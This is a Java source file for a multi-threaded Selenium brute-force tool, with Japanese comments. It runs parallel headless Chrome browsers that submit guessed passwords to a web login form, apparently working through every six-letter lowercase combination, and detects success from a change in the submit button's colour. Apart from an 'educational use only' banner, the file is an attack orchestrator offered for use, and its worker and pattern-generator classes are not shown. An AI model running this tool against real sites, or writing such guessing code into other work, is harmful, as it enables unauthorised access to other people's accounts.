package com.bruteforce;

import org.openqa.selenium.*;
import org.openqa.selenium.chrome.ChromeDriver;
import org.openqa.selenium.chrome.ChromeOptions;
import org.openqa.selenium.support.ui.WebDriverWait;
import org.openqa.selenium.support.ui.ExpectedConditions;
import java.time.Duration;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;
import java.util.logging.*;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.List;

public class BruteForceTester {

    // Configuration
    private static final String TARGET_URL = "https://example.com"; // ターゲットURLを設定
    private static final String INPUT_SELECTOR = "#password"; // 入力フィールドのセレクター
    private static final String BUTTON_SELECTOR = "button[type='submit'].cm-button"; // ボタンのセレクター
    private static final int THREAD_COUNT = 4; // 並列ブラウザ数
    private static final int BATCH_SIZE = 1000; // 各スレッドが処理するバッチサイズ

    private static final Logger logger = Logger.getLogger(BruteForceTester.class.getName());
    private static final AtomicBoolean foundMatch = new AtomicBoolean(false);
    private static final AtomicBoolean shutdownRequested = new AtomicBoolean(false);
    private static final AtomicLong totalAttempts = new AtomicLong(0);
    private static final AtomicLong startTime = new AtomicLong(System.currentTimeMillis());
    private static volatile String successPattern = null;
    private static volatile ExecutorService executorRef = null;

    // 色変化検出用
    private static String originalButtonColor = null;
    private static final Object colorLock = new Object();

    public static void main(String[] args) {
        setupLogger();

        System.out.println("========================================");
        System.out.println("  高速ブルートフォーステスター");
        System.out.println("  警告: 教育目的のみで使用してください");
        System.out.println("========================================");
        System.out.println("開始時刻: " + LocalDateTime.now().format(DateTimeFormatter.ISO_LOCAL_TIME));
        System.out.println("スレッド数: " + THREAD_COUNT);
        System.out.println("目標URL: " + TARGET_URL);
        System.out.println("----------------------------------------");

        ExecutorService executor = Executors.newFixedThreadPool(THREAD_COUNT);
        executorRef = executor;
        CompletionService<String> completionService = new ExecutorCompletionService<>(executor);

        // パターンジェネレーターの初期化
        PatternGenerator generator = new PatternGenerator();

        // シャットダウンフック: Ctrl+C で確実に停止
        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            System.out.println("\nシャットダウン中...");
            shutdownRequested.set(true);
            foundMatch.set(true); // ワーカーのループを止める
            if (executorRef != null) {
                executorRef.shutdownNow();
            }
            // ChromeDriverプロセスを強制終了
            try {
                ProcessBuilder pb = new ProcessBuilder("taskkill", "/F", "/IM", "chromedriver.exe", "/T");
                pb.redirectErrorStream(true);
                pb.start().waitFor();
            } catch (Exception ignored) {}
            try {
                ProcessBuilder pb = new ProcessBuilder("taskkill", "/F", "/IM", "chrome.exe", "/T");
                pb.redirectErrorStream(true);
                pb.start().waitFor();
            } catch (Exception ignored) {}
            printFinalStats();
        }));

        try {
            // 初期色を取得するための一時的なブラウザ
            initializeOriginalColor();

            // 各スレッドにタスクを割り当て
            List<Future<String>> futures = new ArrayList<>();
            for (int i = 0; i < THREAD_COUNT; i++) {
                final int threadId = i;
                Future<String> future = completionService.submit(() -> {
                    return new BrowserWorker(threadId, generator).run();
                });
                futures.add(future);
            }

            // 進捗モニタリングスレッド
            startProgressMonitor();

            // 最初に完了したスレッドの結果を待つ
            String result = completionService.take().get();

            if (result != null) {
                System.out.println("\n✓ 成功! パターンを発見: " + result);
                successPattern = result;
                foundMatch.set(true);
            }

        } catch (Exception e) {
            logger.severe("エラーが発生しました: " + e.getMessage());
            e.printStackTrace();
        } finally {
            executor.shutdownNow();
            try {
                if (!executor.awaitTermination(5, java.util.concurrent.TimeUnit.SECONDS)) {
                    System.out.println("スレッドが停止しません。強制終了します...");
                    // ChromeDriverプロセスを強制終了
                    new ProcessBuilder("taskkill", "/F", "/IM", "chromedriver.exe", "/T")
                        .redirectErrorStream(true).start().waitFor();
                }
            } catch (Exception ignored) {}
            if (!shutdownRequested.get()) {
                printFinalStats();
            }
        }
    }

    private static void initializeOriginalColor() {
        ChromeOptions options = new ChromeOptions();
        options.addArguments("--headless", "--disable-gpu", "--no-sandbox");
        WebDriver driver = new ChromeDriver(options);

        try {
            driver.get(TARGET_URL);
            WebElement button = driver.findElement(By.cssSelector(BUTTON_SELECTOR));
            originalButtonColor = button.getCssValue("background-color");
            System.out.println("初期ボタン色: " + originalButtonColor);
        } finally {
            driver.quit();
        }
    }

    private static void startProgressMonitor() {
        Thread monitor = new Thread(() -> {
            while (!foundMatch.get()) {
                try {
                    Thread.sleep(5000); // 5秒ごとに進捗表示
                    long attempts = totalAttempts.get();
                    long elapsed = System.currentTimeMillis() - startTime.get();
                    double rate = (attempts * 1000.0) / elapsed;
                    double progress = (attempts / 308915776.0) * 100;

                    System.out.printf("\r進捗: %.2f%% | 試行: %,d | 速度: %.0f/秒",
                                     progress, attempts, rate);
                } catch (InterruptedException e) {
                    break;
                }
            }
        });
        monitor.setDaemon(true);
        monitor.start();
    }

    private static void printFinalStats() {
        long elapsed = System.currentTimeMillis() - startTime.get();
        long attempts = totalAttempts.get();

        System.out.println("\n\n========================================");
        System.out.println("  実行結果");
        System.out.println("========================================");
        System.out.println("終了時刻: " + LocalDateTime.now().format(DateTimeFormatter.ISO_LOCAL_TIME));
        System.out.println("総試行回数: " + String.format("%,d", attempts));
        System.out.println("実行時間: " + (elapsed / 1000) + " 秒");
        System.out.println("平均速度: " + String.format("%,.0f", (attempts * 1000.0) / elapsed) + " パターン/秒");

        if (successPattern != null) {
            System.out.println("発見パターン: " + successPattern);
        } else {
            System.out.println("パターンは見つかりませんでした");
        }
        System.out.println("========================================");
    }

    private static void setupLogger() {
        try {
            FileHandler fileHandler = new FileHandler("bruteforce.log");
            fileHandler.setFormatter(new SimpleFormatter());
            logger.addHandler(fileHandler);
            logger.setLevel(Level.INFO);
        } catch (Exception e) {
            System.err.println("ログ設定エラー: " + e.getMessage());
        }
    }

    // Getters for other classes
    public static AtomicBoolean getFoundMatch() { return foundMatch; }
    public static AtomicLong getTotalAttempts() { return totalAttempts; }
    public static String getOriginalButtonColor() { return originalButtonColor; }
    public static String getTargetUrl() { return TARGET_URL; }
    public static String getInputSelector() { return INPUT_SELECTOR; }
    public static String getButtonSelector() { return BUTTON_SELECTOR; }
}